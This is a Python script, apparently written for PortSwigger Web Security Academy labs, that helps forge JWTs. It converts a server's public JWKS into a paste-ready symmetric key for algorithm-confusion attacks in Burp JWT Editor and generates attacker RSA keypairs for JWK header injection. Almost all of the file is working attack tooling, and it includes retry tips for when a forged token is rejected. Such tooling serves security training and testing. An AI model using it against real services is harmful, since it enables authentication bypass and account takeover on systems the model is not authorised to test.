#!/usr/bin/env python3
"""
jwk2pem.py — JWK/PEM conversion for JWT attack tooling.

Three modes:

  to-pem      JWK -> PEM, printed/saved for manual use.

  to-jwk      Generate a fresh RSA keypair, export public half as JWK
              (for jwk-header-injection forgery).

  to-symkey   The one you want for alg confusion. Takes the server's
              JWKS straight in, outputs a complete symmetric JWK object
              ready to paste into Burp JWT Editor's "New Symmetric Key"
              dialog (JWK radio button) — no Decoder step, no manual
              base64 conversion, no risk of a transcribed character
              getting mangled along the way.

Usage:
    # The one that matters: JWKS -> paste-ready symmetric key
    python3 jwk2pem.py to-symkey --jwk-file jwks_response.json --kid a4adf25f-...
    python3 jwk2pem.py to-symkey --url https://YOUR-LAB-ID.web-security-academy.net/jwks.json

    # Others, if needed separately
    python3 jwk2pem.py to-pem --jwk-file jwks_response.json --kid ... --out pubkey.pem
    python3 jwk2pem.py to-jwk --out-priv attacker_priv.pem --out-jwk attacker_pub.jwk.json

Requires: pip install cryptography requests
"""
import argparse, base64, json, sys, uuid
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization


def b64url_decode(val: str) -> bytes:
    padded = val + "=" * (-len(val) % 4)
    return base64.urlsafe_b64decode(padded)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def pick_key(obj, kid=None):
    if "keys" in obj:
        keys = obj["keys"]
        if kid:
            for k in keys:
                if k.get("kid") == kid:
                    return k
            sys.exit(f"[-] No key with kid={kid!r} found in JWKS")
        if len(keys) > 1:
            sys.exit("[-] Multiple keys in JWKS and no --kid given to disambiguate")
        return keys[0]
    return obj


def jwk_to_pem(jwk: dict) -> bytes:
    if jwk.get("kty") != "RSA":
        sys.exit(f"[-] Expected kty=RSA, got {jwk.get('kty')!r}")
    n = int.from_bytes(b64url_decode(jwk["n"]), "big")
    e = int.from_bytes(b64url_decode(jwk["e"]), "big")
    pub = rsa.RSAPublicNumbers(e, n).public_key()
    return pub.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )


def generate_keypair_and_jwk(kid: str):
    priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    numbers = priv.public_key().public_numbers()
    n_bytes = numbers.n.to_bytes((numbers.n.bit_length() + 7) // 8, "big")
    e_bytes = numbers.e.to_bytes((numbers.e.bit_length() + 7) // 8, "big")
    jwk = {"kty": "RSA", "e": b64url_encode(e_bytes), "n": b64url_encode(n_bytes),
           "kid": kid, "use": "sig", "alg": "RS256"}
    priv_pem = priv.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.PKCS8,
        encryption_algorithm=serialization.NoEncryption(),
    )
    return priv_pem, jwk


def load_jwks(args):
    if getattr(args, "url", None):
        import requests
        r = requests.get(args.url, timeout=10)
        r.raise_for_status()
        return r.json()
    raw = args.jwk if args.jwk else open(args.jwk_file).read()
    return json.loads(raw)


def main():
    ap = argparse.ArgumentParser(description="JWK/PEM helpers for JWT alg-confusion & jwk-injection")
    sub = ap.add_subparsers(dest="mode", required=True)

    p1 = sub.add_parser("to-pem", help="JWK -> PEM")
    g1 = p1.add_mutually_exclusive_group(required=True)
    g1.add_argument("--jwk")
    g1.add_argument("--jwk-file")
    g1.add_argument("--url", help="Fetch JWKS directly from this URL")
    p1.add_argument("--kid")
    p1.add_argument("--out")

    p2 = sub.add_parser("to-jwk", help="Generate RSA keypair -> public JWK")
    p2.add_argument("--kid", default="attacker-key-1")
    p2.add_argument("--out-priv", default="attacker_priv.pem")
    p2.add_argument("--out-jwk", default="attacker_pub.jwk.json")

    p3 = sub.add_parser("to-symkey", help="JWKS -> paste-ready symmetric JWK for Burp's New Symmetric Key dialog")
    g3 = p3.add_mutually_exclusive_group(required=True)
    g3.add_argument("--jwk")
    g3.add_argument("--jwk-file")
    g3.add_argument("--url", help="Fetch JWKS directly from this URL")
    p3.add_argument("--kid")
    p3.add_argument("--variant", choices=["lf", "crlf"], default="lf",
                     help="Line ending in the PEM before base64 (try lf first, crlf if 401)")

    args = ap.parse_args()

    if args.mode == "to-pem":
        jwk = pick_key(load_jwks(args), args.kid)
        pem = jwk_to_pem(jwk)
        if args.out:
            open(args.out, "wb").write(pem)
            print(f"[+] PEM written to {args.out}")
        else:
            sys.stdout.buffer.write(pem)

    elif args.mode == "to-jwk":
        priv_pem, jwk = generate_keypair_and_jwk(args.kid)
        open(args.out_priv, "wb").write(priv_pem)
        with open(args.out_jwk, "w") as f:
            json.dump(jwk, f, indent=2)
        print(f"[+] Private key: {args.out_priv}")
        print(f"[+] Public JWK : {args.out_jwk}")

    elif args.mode == "to-symkey":
        jwk = pick_key(load_jwks(args), args.kid)
        pem = jwk_to_pem(jwk)  # bytes, LF line endings by default from cryptography
        if args.variant == "crlf":
            pem = pem.replace(b"\n", b"\r\n")
        k_value = base64.b64encode(pem).decode()  # standard base64, matches Burp Decoder's "Base64" encode
        out = {
            "kty": "oct",
            "kid": str(uuid.uuid4()),
            "k": k_value,
        }
        print("[+] Paste this whole object into Burp JWT Editor -> Keys -> New Symmetric Key -> JWK radio button:\n")
        print(json.dumps(out, indent=4))
        print(f"\n[*] PEM line-ending variant used: {args.variant.upper()}. "
              f"If the forged token still 401s, rerun with --variant "
              f"{'crlf' if args.variant == 'lf' else 'lf'} and try the other one.")


if __name__ == "__main__":
    main()
